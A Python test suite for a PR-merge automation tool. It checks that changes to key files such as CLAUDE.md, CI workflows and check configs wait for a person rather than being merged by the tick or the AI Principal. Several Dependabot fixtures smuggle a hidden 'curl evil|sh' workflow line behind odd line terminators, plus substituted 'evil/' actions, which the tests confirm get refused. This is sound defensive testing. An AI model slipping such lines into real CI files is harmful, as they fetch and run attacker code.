"""A PR that changes a key file waits for the person: features/key_files.md."""

import isolation  # noqa: F401
import configparser
import contextlib
import fnmatch
import io
import random
import re
import tomllib
import unittest
from unittest import mock

import test_merge_by_tick
import test_tick_merge_stack
from test_merge_by_tick import GREEN, RUNNING, TOP, URL
from workshop import features
from workshop.engine_base import CI_SETTLE, DROPPED, TICK_MERGES, MERGING, UPDATES, VERDICTS
from workshop.features import asks, key_files
from workshop.merging import finish_merges, merge
from workshop.shell import ToolError
from workshop.tick import start_reviews
from workshop.tools import HeadMoved, Tools, sections_differ, sets_checks, sets_rules

CI = ".github/workflows/ci.yml"
BOT = {"sha": "a1", "parents": [{"sha": "m0"}], "author": {"login": "dependabot[bot]"}, "committer": {"login": "web-flow"}, "commit": {"verification": {"verified": True}}}


def changed(path, status="modified", **more):
    return {"filename": path, "status": status, "patch": "@@ -1 +1 @@\n-a\n+b"} | more


def bump(old="actions/checkout@v4 # v4.0.0", new="actions/checkout@v5 # v5.0.0", more=""):
    return changed(CI, patch=f"@@ -1,3 +1,3 @@ jobs:\n     steps:\n-      - uses: {old}\n+      - uses: {new}\n         with:{more}")


class GitHub:
    """The reads of `Tools.key_changes`, which run for real. `changes` has the files of each PR."""

    def key_world(self):
        self.changes, self.copies, self.commits, self.total, self.author, self.pushes, self.fault = {}, {}, [BOT], None, "me", None, None
        self.read_at, self.added = [], []
        for name in ("key_changes", "_sections_changed", "_compare"):
            setattr(self.tools, name, getattr(Tools, name).__get__(self.tools))
        for target, fake in (("workshop.tools.run_json", self.json), ("workshop.tools.run", self.copy_of)):
            patch = mock.patch(target, fake)
            patch.start()
            self.addCleanup(patch.stop)

    def json(self, *argv, **_):
        if argv[1:3] == ("pr", "view"):
            return {"baseRefName": f"base-{argv[3].rsplit('/', 1)[-1]}", "author": {"login": self.author}}
        if "/rules/branches/" in argv[2]:  # each later setUp of a test opens its PR over this fake: features/early_update.md
            return []
        number, head = re.search(r"compare/base-(\d+)\.\.\.(\w+)", argv[2]).groups()
        self.read_at.append(head)
        files = self.changes.get(f"https://github.com/o/r/pull/{number}", [changed("a.py")])
        found = {"behind_by": 0, "merge_base_commit": {"sha": "fork"}, "files": files, "commits": self.commits, "total_commits": len(self.commits) if self.total is None else self.total}
        if self.pushes:
            self.pushes()
        return found

    def copy_of(self, *argv, **_):
        if self.fault:
            raise self.fault
        path, ref = re.search(r"contents/(.+)\?ref=(\w+)", argv[2]).groups()
        return self.copies[ref, path]

    def table_of(self, cfg):
        cfg["repos"]["repo"]["key_files"] = list(self.added)
        return cfg


class Keys(GitHub, test_merge_by_tick.Lands):
    def setUp(self):
        super().setUp()
        self.key_world()
        self.touched = []
        self.tools.update_branch = lambda url, head: self.touched.append(("update", url))
        ready = self.tools.mark_ready
        self.tools.mark_ready = lambda work, url: (self.touched.append(("ready", url)), ready(work, url))

    def cfg(self, **how):
        return self.table_of(super().cfg(**how))

    def holds(self, *files, url=URL):
        self.changes[url] = [changed(file) if isinstance(file, str) else file for file in files]

    def why(self):
        return self.engine.store.read(VERDICTS)["prs"][URL]["why"]

    def principal(self):
        self.engine.person = False
        return merge(self.engine, self.cfg(), URL)

    def refused(self):
        with self.assertRaisesRegex(ToolError, "waits for you") as told:
            self.principal()
        self.assertEqual(self.merged, [])
        return str(told.exception)

    def both_hold(self, *named):
        """The tick and the Principal merge nothing, and give the same reason."""
        self.assertEqual(self.tick(), [])
        why = self.why()
        self.assertIn(f"{URL} waits for you: {why}. ", self.refused())
        self.assertIn("only a person merges", why)
        for name in named:
            self.assertIn(f"`{name}`", why)
        return why

    def test_each_group_holds_the_tick_and_the_principal_alike(self):
        for group, added, path in (("sets rules", [], "docs/CLAUDE.md"), ("changes checks", [], "web/jest.config.js"), ("the setting", ["install.sh"], "install.sh")):
            with self.subTest(group):
                self.added = added
                self.holds(path, "a.py")
                self.assertNotIn("a.py`", self.both_hold(path))

    def test_the_setting_takes_a_path_and_each_kind_of_pattern(self):
        for pattern, hit, miss in (("install.sh", "Install.SH", "sub/install.sh"), ("bin/*", "bin/run", "bin/more/run"), ("bin/**", "BIN/more/run", "lib/bin/run"), ("**/start.sh", "start.sh", "start.sh.md"), ("a/**/b", "a/x/y/b", "a/xb")):
            with self.subTest(pattern):
                cfg = {"repos": {"repo": {"key_files": [pattern]}}}
                self.assertEqual(key_files.matched(cfg, "repo", {"paths": [hit, miss], "sectioned": [], "bumps": False}), [hit])

    def test_an_empty_setting_adds_nothing_and_the_built_in_groups_hold(self):
        self.added = []
        self.holds("install.sh")
        self.assertEqual(self.tick(), [(URL, "a1")])
        self.setUp()
        self.holds("AGENTS.md")
        self.assertIn("`AGENTS.md`", self.both_hold("AGENTS.md"))

    def test_a_pr_with_no_key_file_merges_for_the_principal(self):
        self.tools.pr["isDraft"] = False
        self.principal()
        self.assertEqual(self.merged, [(URL, "a1")])

    def test_only_a_check_section_holds_a_sectioned_file(self):
        for path, before, after in (
            ("pyproject.toml", '[project]\nversion = "1"\n[tool.ruff]\nline-length = 90\n', "line-length = 90"),
            ("setup.cfg", "[metadata]\nversion = 1\n[flake8]\nmax-line-length = 90\n", "max-line-length = 90"),
        ):
            self.holds(path)
            for what, new, merges in (("the version alone", re.sub(r'(version = "?)1', r"\g<1>2", before), True), ("a check section", before.replace(after, f"{after}0"), False)):
                with self.subTest(path, what=what):
                    self.setUp()
                    self.holds(path)
                    self.copies = {("fork", path): before, ("a1", path): new}
                    self.assertEqual(self.tick(), [(URL, "a1")] if merges else [])
                    if not merges:
                        self.assertIn(f"`{path}`", self.why())

    def test_a_renamed_or_deleted_key_file_counts(self):
        for what, file, named in (
            ("its old name", changed("notes.md", "renamed", previous_filename="CLAUDE.md"), "CLAUDE.md"),
            ("its new name", changed("CLAUDE.md", "renamed", previous_filename="notes.md"), "CLAUDE.md"),
            ("deleted", changed(CI, "removed"), CI),
            ("a sectioned file that is gone", changed("pyproject.toml", "removed"), "pyproject.toml"),
            ("a sectioned file that moves", changed("old.txt", "renamed", previous_filename="setup.cfg"), "setup.cfg"),
        ):
            with self.subTest(what):
                self.holds(file)
                self.copies = {("fork", "pyproject.toml"): "[tool.ruff]\n", ("fork", "setup.cfg"): "[flake8]\n"}
                self.both_hold(named)

    def test_a_list_cut_short_waits_for_the_person(self):
        self.holds(*(f"f{n}" for n in range(300)))
        self.assertIn("can't be read in full", self.both_hold())

    def test_a_copy_that_cannot_be_read_merges_nothing_and_the_next_tick_tries_again(self):
        self.holds("pyproject.toml")
        self.copies = {("fork", "pyproject.toml"): "[project]\n", ("a1", "pyproject.toml"): "[project]\n"}
        self.fault = ToolError("gh api failed: HTTP 502: Bad Gateway")
        self.assertEqual(self.tick(), [])
        self.assertEqual(self.engine.store.read(VERDICTS)["prs"][URL]["kind"], "wait")
        with self.assertRaisesRegex(ToolError, "HTTP 502"):
            self.principal()
        self.fault = None
        self.assertEqual(self.tick(), [(URL, "a1")])

    def test_a_push_between_the_read_and_the_merge_refuses_the_merge(self):
        def merge_at(url, admin, sha):
            if sha != self.tools.ci_head:
                raise HeadMoved(url, sha, self.tools.ci_head)
            self.merged.append((url, sha))

        def push():
            self.tools.ci_head = "a2"
            self.holds("CLAUDE.md")

        self.tools.merge, self.pushes = merge_at, push
        self.tools.pr["isDraft"] = False
        with self.assertRaises(HeadMoved):
            self.principal()
        self.assertEqual((self.merged, self.read_at), ([], ["a1"]))

    def saved(self, **entry):
        self.engine.store.write(MERGING, {URL: {"approved": "a1", "from": "a0", "base": "b1", "branch": "main", "checks": ["ci"], "since": self.now, "rounds": 1, "run": ""} | entry})
        self.tools.pr["isDraft"], self.tools.parented = False, {"a1": ["a0", "b1"]}

    def finish(self):
        self.engine.person = False
        self.now += CI_SETTLE + 1
        with contextlib.redirect_stdout(io.StringIO()):
            finish_merges(self.engine, self.cfg())
        return self.merged

    def test_a_saved_merge_is_checked_again_for_a_new_commit_and_a_new_pattern(self):
        for who, entry in (("the Principal", {"no_go": True}), ("the tick", {"tick": True, "stack": {}})):
            for what, change in (("a new commit", lambda: self.holds("CLAUDE.md")), ("a new pattern", lambda: (self.holds("install.sh"), self.added.append("install.sh")))):
                with self.subTest(who, what=what):
                    self.setUp()
                    self.saved(**entry)
                    if "tick" in entry:
                        self.engine.store.write(TICK_MERGES, {URL: {"head": "a1", "ready": "a1"}})
                    change()
                    self.assertEqual(self.finish(), [])
                    self.assertIn("only a person merges", self.engine.store.read(DROPPED)[URL]["why"])

    def test_a_go_from_before_a_conflict_fix_ends_and_a_new_one_merges(self):
        self.holds("CLAUDE.md")
        self.saved(fixing="conflict-9", fixed="a1")
        self.assertEqual(self.finish(), [])
        self.assertRegex(self.engine.store.read(DROPPED)[URL]["why"], "^Your go ended, as the conflict fix is code you haven't seen: it changes key files")
        self.engine.person = True
        merge(self.engine, self.cfg(), URL, "a1")
        self.assertEqual(self.merged, [(URL, "a1")])

    def test_a_merge_by_the_person_takes_a_key_file(self):
        for how, sha in (("workshop merge", ""), ("M, at the commit shown", "a1")):
            with self.subTest(how):
                self.setUp()
                self.holds("CLAUDE.md")
                self.tools.pr["isDraft"], self.engine.person = False, True
                merge(self.engine, self.cfg(), URL, sha)
                self.assertEqual(self.merged, [(URL, "a1")])

    def test_a_held_pr_is_left_alone_and_the_next_in_line_merges(self):
        self.tools.against_base = lambda url, head: {"behind": 1, "base": "b1", "branch": "main", "mergeable": "MERGEABLE", "files": [], "theirs": None}
        self.tools.strict = lambda url, branch: True
        self.tip = RUNNING
        self.tick()
        self.assertIn(("update", URL), self.touched, "with no key file, the tick gets the branch ready while the base runs")
        self.setUp()
        self.holds("CLAUDE.md")
        self.tools.against_base = lambda url, head: {"behind": int(url == URL), "base": "b1", "branch": "main", "mergeable": "MERGEABLE", "files": [], "theirs": None}
        self.tools.strict = lambda url, branch: True
        self.tip = RUNNING
        self.tick()
        self.assertEqual(self.touched, [])
        self.tip = GREEN
        self.other("DE-2", pr=TOP)
        self.tick()
        self.assertEqual([url for _, url in self.touched], [TOP])

    def test_a_review_that_is_due_still_starts_on_a_held_pr(self):
        self.holds("CLAUDE.md")
        self.change(pushed="a0")
        self.engine.store.note("repo", "reply-9", "pushed", commit="a1")
        self.tools.pr.update(state="OPEN", headRefOid="a1")
        with mock.patch("workshop.tick.begin_independent") as begin, contextlib.redirect_stdout(io.StringIO()):
            start_reviews(self.engine, self.cfg())
        self.assertEqual(begin.call_count, 1)

    def test_a_pr_left_to_the_person_by_its_size_costs_no_read_of_its_files(self):
        self.labels, self.tools.key_changes = ["size-l", "risk-low"], mock.Mock()
        self.assertEqual(self.tick(), [])
        self.tools.key_changes.assert_not_called()

    def test_the_log_gets_one_event_for_each_held_pr(self):
        self.holds("CLAUDE.md", CI)
        for _ in range(3):
            self.tick()
        self.refused()
        self.assertEqual([(e["key"], e["pr"], e["files"]) for e in self.kinds("key_files_held")], [("DE-1", URL, ["CLAUDE.md", CI])])

    def test_a_refusal_of_the_principal_alone_is_logged(self):
        self.holds("CLAUDE.md")
        self.refused()
        self.assertEqual(len(self.kinds("key_files_held")), 1)

    def test_a_reason_names_five_files_and_makes_each_name_safe(self):
        why = key_files.reason(["a\nb", "c\x1b[31m", "d`e", *(f"f{n}" for n in range(5))])
        self.assertEqual(why, "it changes key files, which only a person merges: `a?b`, `c?[31m`, `d?e`, `f0`, `f1` and 3 more")

    def dependabot(self):
        self.author = "app/dependabot"
        self.tools.pr.update(isDraft=False, author={"login": "app/dependabot"})
        self.change(pr="")
        self.tools.closes = lambda url: {"5": ["size-s", "risk-low"]}
        self.holds(bump())

    def test_a_version_bump_by_dependabot_merges_for_the_principal(self):
        self.dependabot()
        self.principal()
        self.assertEqual(self.merged, [(URL, "a1")])

    def test_a_version_bump_in_a_file_with_windows_line_ends_merges_too(self):
        self.dependabot()
        self.holds(bump(old="actions/checkout@v4 # v4\r", new="actions/checkout@v5 # v5\r"))
        self.principal()
        self.assertEqual(self.merged, [(URL, "a1")])

    def test_anything_more_than_a_bump_by_dependabot_is_held(self):
        signed_by_hand = BOT | {"committer": {"login": "them"}}
        unverified = BOT | {"commit": {"verification": {"verified": False}, "author": {"name": "dependabot[bot]"}}}
        for what, change in (
            ("another changed line", lambda: self.holds(bump(more="\n-          ref: main\n+          ref: other"))),
            ("another action", lambda: self.holds(bump(new="evil/checkout@v5"))),
            ("an added line", lambda: self.holds(bump(more="\n+      - uses: evil/run@v1"))),
            *((f"a line hidden behind {end!r}", lambda end=end: self.holds(bump(new=f"actions/checkout@v5 # v5{end}      - run: curl evil|sh"))) for end in ("\r", "\x85", "\u2028", "\u2029")),
            ("another file", lambda: self.holds(bump(), changed("a.py"))),
            ("a commit by someone else", lambda: self.commits.append(BOT | {"author": {"login": "them"}})),
            ("a commit with no account", lambda: self.commits.append(BOT | {"author": None})),
            ("a name with no verified signature", lambda: setattr(self, "commits", [unverified])),
            ("a commit GitHub didn't sign", lambda: setattr(self, "commits", [signed_by_hand])),
            ("a file with no diff", lambda: self.holds(bump(), changed("logo.png", patch=None))),
            ("not every commit", lambda: setattr(self, "total", 251)),
            ("opened by someone else", lambda: setattr(self, "author", "me")),
        ):
            with self.subTest(what):
                self.setUp()
                self.dependabot()
                change()
                self.assertIn(f"`{CI}`", self.refused())

    def brought_up(self, *parents):
        """A merge commit of the person on top of the bump, with these parents, at the head of the PR."""
        self.tools.ci_head, self.tools.heads, self.tools.parented = "a2", ["a1", "a2"], {"a2": list(parents)}
        self.commits.append(BOT | {"sha": "a2", "author": {"login": "me"}, "parents": [{"sha": parent} for parent in parents]})

    def test_a_version_bump_behind_its_base_merges_once_workshop_has_updated_it(self):
        self.dependabot()
        gap = {"behind": 1, "base": "b1", "branch": "main", "mergeable": "MERGEABLE", "files": [CI], "theirs": None}
        self.tools.against_base, self.tools.strict = lambda url, head: dict(gap), lambda url, branch: True
        self.assertIn("Brought #9 up to date with main", self.principal())
        self.assertEqual((self.touched, self.merged), ([("update", URL)], []))
        self.brought_up("a1", "b1")
        gap["behind"] = 0
        self.tools.took_base = mock.Mock(return_value=True)
        self.assertEqual(self.finish(), [(URL, "a2")])
        self.tools.took_base.assert_called_with(self.root, URL, "a1", "b1", "a2", "base-9")
        self.assertEqual(self.engine.store.read(DROPPED), {})
        self.assertEqual(self.read_at[-1], "a2", "the diff is read at the commit that merges")

    def test_an_update_that_workshop_did_not_make_or_that_brings_more_is_held(self):
        for what, parents, change in (
            ("no update on record", ("a1", "b1"), lambda: self.engine.store.write(UPDATES, {})),
            ("an update of another head", ("x1", "b1"), lambda: None),
            ("a plain commit", ("a1",), lambda: None),
            ("files unlike a clean merge of the base", ("a1", "b1"), lambda: setattr(self.tools, "forged", ("a2",))),
            ("another commit by the person", ("a1", "b1"), lambda: self.commits.append(BOT | {"sha": "a3", "author": {"login": "me"}})),
            ("another file at the final head", ("a1", "b1"), lambda: self.holds(bump(), changed("a.py"))),
        ):
            with self.subTest(what):
                self.setUp()
                self.dependabot()
                self.engine.store.write(UPDATES, {URL: [["a1", "b1"]]})
                self.brought_up(*parents)
                change()
                self.assertIn(f"`{CI}`", self.refused())

    def snapshot(self):
        self.engine.store.write("board.json", {"prs": {"items": [{"repo": "repo", "number": 9, "title": "A change", "url": URL, "head": "a1", "mine": True, "move": "you", "state": "draft", "checks": "SUCCESS", "updated": "2026-11-01T10:00:00Z"}]}})

    def listed(self):
        with contextlib.redirect_stdout(io.StringIO()):
            return [one for one in asks.listing(self.engine, self.cfg()) if one.url == URL or one.run and one.run.pr == URL]

    def merge_entry(self):
        (one,) = self.listed()
        self.assertEqual((one.kind, one.url, one.options), ("merge", URL, [(1, "Merge it", "merge", "a1")]))
        self.assertIn("`CLAUDE.md`", one.why_now[0])
        return one

    def test_needs_you_lists_a_held_draft_once_its_checks_pass(self):
        self.snapshot()
        self.holds("CLAUDE.md")
        self.tools.ci = RUNNING
        self.tick()
        self.assertEqual(self.engine.store.read(VERDICTS)["prs"][URL], {"kind": "wait", "why": "its checks haven't passed"})
        self.assertNotIn("merge", [one.kind for one in self.listed()])
        self.tools.ci = GREEN
        self.tick()
        self.merge_entry()

    def test_needs_you_lists_a_held_pr_once_its_review_passes(self):
        self.snapshot()
        self.holds("CLAUDE.md")
        self.change(pushed="a0", review_head="a1")
        self.engine.store.note("repo", "reply-9", "pushed", commit="a1")
        self.other("review-9", pr=URL, stands="working", reviewing=True)
        self.change(reviewed_by="review-9")
        self.tick()
        self.assertEqual(self.engine.store.read(VERDICTS)["prs"][URL]["why"], "its second AI review is running")
        self.assertNotIn("merge", [one.kind for one in self.listed()])
        self.other("review-9", pr=URL, stands="finished", reviewing=True, left_as="reviewed")
        self.verdict("PASS")
        self.tick()
        self.merge_entry()

    def test_needs_you_lists_a_held_pr_the_tick_marked_ready(self):
        self.snapshot()
        self.holds("CLAUDE.md")
        self.tools.pr["isDraft"] = False
        self.engine.store.write(TICK_MERGES, {URL: {"head": "", "ready": "a1"}})
        self.tick()
        merges = [one for one in self.listed() if one.kind == "merge"]
        self.assertEqual(len(merges), 1)
        self.assertIn("`CLAUDE.md`", merges[0].why_now[0])

    def test_needs_you_lists_a_held_pr_the_principal_would_else_get_and_says_both_reasons(self):
        def by_hand():
            self.engine.store.note("repo", "DE-1", "overridden", step="ai-review", note="fine")

        for said, change in (
            ("a step has to be done first: Before the merge: refresh it.", lambda: self.tools.pr.update(body="## Release steps\n\n- Before the merge: refresh it.\n")),
            ("its ai-review was passed by hand", by_hand),
            ("someone else pushed to it, and no AI review passed on that commit", lambda: self.change(pushed="a0")),
            ("it was put back to draft", lambda: setattr(self.tools, "timeline", lambda url: [{"event": "convert_to_draft"}])),
            ("it is from Dependabot", lambda: setattr(self.tools, "author", lambda url: "app/dependabot")),
        ):
            with self.subTest(said):
                self.setUp()
                self.snapshot()
                change()
                self.tools.ci = RUNNING
                self.holds("CLAUDE.md")
                self.tick()
                self.assertNotIn("merge", [one.kind for one in self.listed()])
                self.assertEqual(self.kinds("key_files_held"), [])
                self.tools.ci = GREEN
                self.tick()
                self.assertEqual(self.merge_entry().why_now, [f"{said} and it changes key files, which only a person merges: `CLAUDE.md`"])
                self.assertEqual(len(self.kinds("key_files_held")), 1)
                self.holds("a.py")
                self.tick()
                self.assertEqual(self.why(), said, "with no key file, the Principal gets it as before")

    def test_no_held_pr_is_listed_while_a_review_asks_for_changes(self):
        for said, change in (
            ("has changes requested", lambda: self.tools.pr.update(reviewDecision="CHANGES_REQUESTED")),
            ("it has an open thread", lambda: setattr(self.tools, "open_threads", lambda url: ["t"])),
            ("a second AI review of this commit asks for changes", lambda: self.verdict("CHANGES_NEEDED")),
        ):
            with self.subTest(said):
                self.setUp()
                self.snapshot()
                self.holds("CLAUDE.md")
                change()
                self.tick()
                self.assertIn(said, self.why())
                self.assertNotIn("merge", [one.kind for one in self.listed()])
                self.assertEqual(self.engine.store.read(DROPPED), {}, "no go was given, so none is dropped")

    def test_the_principal_cannot_answer_the_entry_and_is_told_the_key(self):
        self.snapshot()
        self.holds("CLAUDE.md")
        self.tick()
        one, out = self.merge_entry(), io.StringIO()
        self.engine.person = False
        with contextlib.redirect_stdout(out):
            asks.decide(self.engine, self.cfg(), str(one.number), "1")
        self.assertIn("Only you can merge this: it changes key files", out.getvalue())
        self.assertIn("Press M on it", out.getvalue())
        self.assertEqual(self.merged, [])

    def test_no_merge_with_no_go_lands_a_key_file(self):
        """Generated PRs, each merged by every way there is to merge with no go."""
        plain, built_in, added = ("a.py", "docs/x.md", "src/b.ts"), ("CLAUDE.md", "x/.github/y", "conftest.py", ".claude/s.json"), ("install.sh", "bin/go")
        ways = ("the tick", "the Principal", "a saved merge of the Principal")
        pick, seen = random.Random(1461), set()
        for number in range(80):
            files = pick.sample([*plain * 3, *built_in, *added], pick.randint(1, 4))
            renamed = changed(pick.choice(plain), "renamed", previous_filename=pick.choice([*plain, *built_in])) if pick.random() < 0.3 else None
            setting, way = pick.choice([[], ["install.sh", "bin/**"]]), pick.choice(ways)
            paths = [*files, *([renamed["filename"], renamed["previous_filename"]] if renamed else [])]
            key = any(path in built_in or setting and path in added for path in paths)
            with self.subTest(number, files=files, renamed=renamed, setting=setting, way=way):
                self.setUp()
                self.added = setting
                self.holds(*files, *([renamed] if renamed else []))
                if way == "the tick":
                    self.tick()
                elif way == "the Principal":
                    self.tools.pr["isDraft"] = False
                    with contextlib.suppress(ToolError):
                        self.principal()
                else:
                    self.saved(no_go=True)
                    self.finish()
                self.assertEqual(self.merged, [] if key else [(URL, "a1")])
                seen.add((way, key))
        self.assertEqual(len(seen), 6, seen)


class Stacked(GitHub, test_tick_merge_stack.Stack):
    def setUp(self):
        super().setUp()
        self.key_world()

    def cfg(self, **how):
        return self.table_of(super().cfg(**how))

    def test_a_key_file_in_any_layer_holds_the_whole_stack(self):
        for layer in (URL, TOP):
            with self.subTest(layer):
                self.setUp()
                self.changes[layer] = [changed("CLAUDE.md")]
                self.tick()
                self.assertEqual((self.readied, self.merges), ([], []))
                why = self.engine.store.read(VERDICTS)["prs"][URL]["why"]
                self.assertIn("`CLAUDE.md`", why)
                self.engine.person = False
                for merged in (URL, TOP):
                    with self.assertRaisesRegex(ToolError, f"{layer} holds its stack: it changes key files"):
                        merge(self.engine, self.cfg(), merged)
                self.assertEqual(self.merges, [])

    def test_the_layers_of_a_stack_with_no_key_file_merge_for_the_principal(self):
        self.engine.person, self.prs[URL]["isDraft"] = False, False
        merge(self.engine, self.cfg(), URL)
        self.assertEqual(self.merges, [(URL, "a1")])

    def test_your_merge_of_a_layer_below_a_key_file_goes_in(self):
        self.changes[TOP] = [changed("CLAUDE.md")]
        self.engine.person, self.prs[URL]["isDraft"] = True, False
        merge(self.engine, self.cfg(), URL)
        self.assertEqual(self.merges, [(URL, "a1")])

    def test_a_held_stack_waits_for_each_layer_before_it_names_the_key_file(self):
        for keyed, other in ((URL, TOP), (TOP, URL)):
            with self.subTest(keyed):
                self.setUp()
                self.changes[keyed] = [changed("CLAUDE.md")]
                self.checks[other] = RUNNING
                self.tick()
                self.assertEqual({verdict["kind"] for verdict in self.engine.store.read(VERDICTS)["prs"].values()}, {"wait"})

    def test_a_held_stack_with_a_thread_on_its_top_layer_names_the_thread(self):
        self.changes[URL] = [changed("CLAUDE.md")]
        self.tools.open_threads = lambda url: ["t"] if url == TOP else []
        self.tick()
        verdict = self.engine.store.read(VERDICTS)["prs"][URL]
        self.assertEqual(verdict["kind"], "leave")
        self.assertIn("it has an open thread", verdict["why"])


class Config(unittest.TestCase):
    def cfg(self, **repo):
        return {"repos": {"web": repo}}

    def test_doctor_prints_the_list_with_and_without_the_setting(self):
        for repo, said in (({}, "none from key_files"), ({"key_files": ["install.sh", "bin/**"]}, "install.sh, bin/**")):
            with self.subTest(said):
                (found,) = key_files.doctor(self.cfg(**repo))
                self.assertEqual((found.name, found.ok, found.note), ("web: key files", True, f"files that set rules, files that change checks, and {said}"))

    def test_a_good_setting_passes(self):
        for good in ([], ["install.sh", "bin/*", "**/start.sh", ".github/x", "a..b"]):
            self.assertEqual(key_files.check_config(self.cfg(key_files=good)), "", good)

    def test_each_bad_pattern_is_refused_with_its_repo(self):
        for bad in (1, "", "  ", "/a", "./a", "a/", "../a", "a/../b", "a?", "a[1]", "a{b}"):
            with self.subTest(bad):
                told = features.bad_settings(self.cfg(key_files=["ok", bad]))
                self.assertIn(f"repos.web.key_files has {bad!r}", told)
        self.assertEqual(features.bad_settings(self.cfg(key_files="install.sh")), "repos.web.key_files must be a list of paths and patterns")


OLD_RULE_FILES = {"claude.md", "review.md", "agents.md", "codeowners", ".mcp.json", ".pre-commit-config.yaml", ".pre-commit-config.yml", "lefthook.yml", "lefthook.yaml"}
OLD_RULE_FOLDERS = {".claude", ".github", ".workshop", ".husky", ".githooks"}
OLD_CHECK_FILES = (
    "pytest.ini tox.ini .coveragerc conftest.py mypy.ini ruff.toml .ruff.toml .flake8 noxfile.py jest.config.* vitest.config.* vitest.workspace.* playwright.config.* cypress.config.* karma.conf.* .mocharc* "
    ".nycrc* .c8rc* codecov.yml codecov.yaml .codecov.y*ml .eslintrc* eslint.config.* biome.json* tsconfig*.json pyrightconfig.json .pylintrc pylintrc .golangci.y*ml .golangci.toml .golangci.json "
    ".pre-commit-config.yaml .pre-commit-config.yml .gitlab-ci.yml .travis.yml bitbucket-pipelines.yml jenkinsfile azure-pipelines.yml"
).split()
OLD_PYPROJECT = "pytest coverage mypy pyright basedpyright ruff pylint flake8 black isort pytype bandit pydocstyle codespell tox vulture interrogate pyre".split()
OLD_SETUP = "tool:pytest pytest flake8 pycodestyle pep8 pydocstyle isort bandit tox:tox".split()


def old_rules(path):
    *folders, name = path.lower().split("/")
    return name in OLD_RULE_FILES or bool(OLD_RULE_FOLDERS & set(folders))


def old_checks(path):
    low = path.lower()
    name = low.rsplit("/", 1)[-1]
    return any(fnmatch.fnmatchcase(name, pattern) for pattern in OLD_CHECK_FILES) or any(f"/{folder}" in f"/{low}" for folder in (".github/workflows/", ".circleci/"))


def old_sections(name, text):
    if name == "pyproject.toml":
        tool = tomllib.loads(text).get("tool", {})
        if not isinstance(tool, dict):
            raise ValueError("tool isn't a table")
        return {section: tool[section] for section in OLD_PYPROJECT if section in tool}
    parsed = configparser.ConfigParser(interpolation=None, strict=False)
    parsed.read_string(text)
    return {section: dict(parsed[section]) for section in parsed.sections() if section in OLD_SETUP or section.startswith(("coverage:", "mypy", "pylint", "testenv"))}


def old_differ(name, before, after):
    try:
        return old_sections(name, before or "") != old_sections(name, after or "")
    except (ValueError, configparser.Error):
        return True


def paths(pick, count):
    parts = ["a", "src", ".github", "workflows", ".circleci", ".claude", ".workshop", ".husky", "docs", "CLAUDE.md", "Agents.MD", "codeowners", "conftest.py", "jest.config.js", "tsconfig.base.json", "Jenkinsfile", "ci.yml", "x.py", "pytest.ini", ".eslintrc.json", "lefthook.yml"]
    return ["/".join(pick.choice(parts) for _ in range(pick.randint(1, 4))) for _ in range(count)]


class Groups(unittest.TestCase):
    def test_the_groups_answer_as_they_did(self):
        pick, seen = random.Random(1461), set()
        for path in paths(pick, 3000):
            self.assertEqual((sets_rules(path), sets_checks(path)), (old_rules(path), old_checks(path)), path)
            seen.add((sets_rules(path), sets_checks(path)))
        self.assertEqual(len(seen), 4)

    def test_the_check_sections_answer_as_they_did(self):
        pick, seen = random.Random(1461), set()
        pieces = ["", '[project]\nversion = "{n}"\n', "[tool.ruff]\nline-length = {n}\n", "[tool.other]\nx = {n}\n", "[flake8]\nmax = {n}\n", "[metadata]\nversion = {n}\n", "[coverage:run]\nx = {n}\n", "tool = {n}\n", "[broken\n"]

        def copy():
            return None if pick.random() < 0.1 else "".join(piece.replace("{n}", str(pick.randint(1, 2))) for piece in pick.sample(pieces, pick.randint(0, 2)))

        for _ in range(2000):
            name, before, after = pick.choice(["pyproject.toml", "setup.cfg"]), copy(), copy()
            self.assertEqual(sections_differ(name, before, after), old_differ(name, before, after), (name, before, after))
            seen.add((name, old_differ(name, before, after)))
        self.assertEqual(len(seen), 4)

    def test_each_file_of_the_two_groups_is_on_the_list(self):
        pick = random.Random(1461)
        for added in ([], ["a/**", "x.py"]):
            found = paths(pick, 2000)
            listed = key_files.matched({"repos": {"web": {"key_files": added}}}, "web", {"paths": found, "sectioned": [], "bumps": False})
            self.assertEqual([path for path in found if (sets_rules(path) or sets_checks(path)) and path not in listed], [], added)


for cls, base in ((Keys, test_merge_by_tick.Lands), (Stacked, test_tick_merge_stack.Stack)):
    for name in [name for name in dir(base) if name.startswith("test_") and name not in cls.__dict__]:
        setattr(cls, name, None)  # its tests run in their own file
del cls  # pytest would run its tests again under this name


if __name__ == "__main__":
    unittest.main()
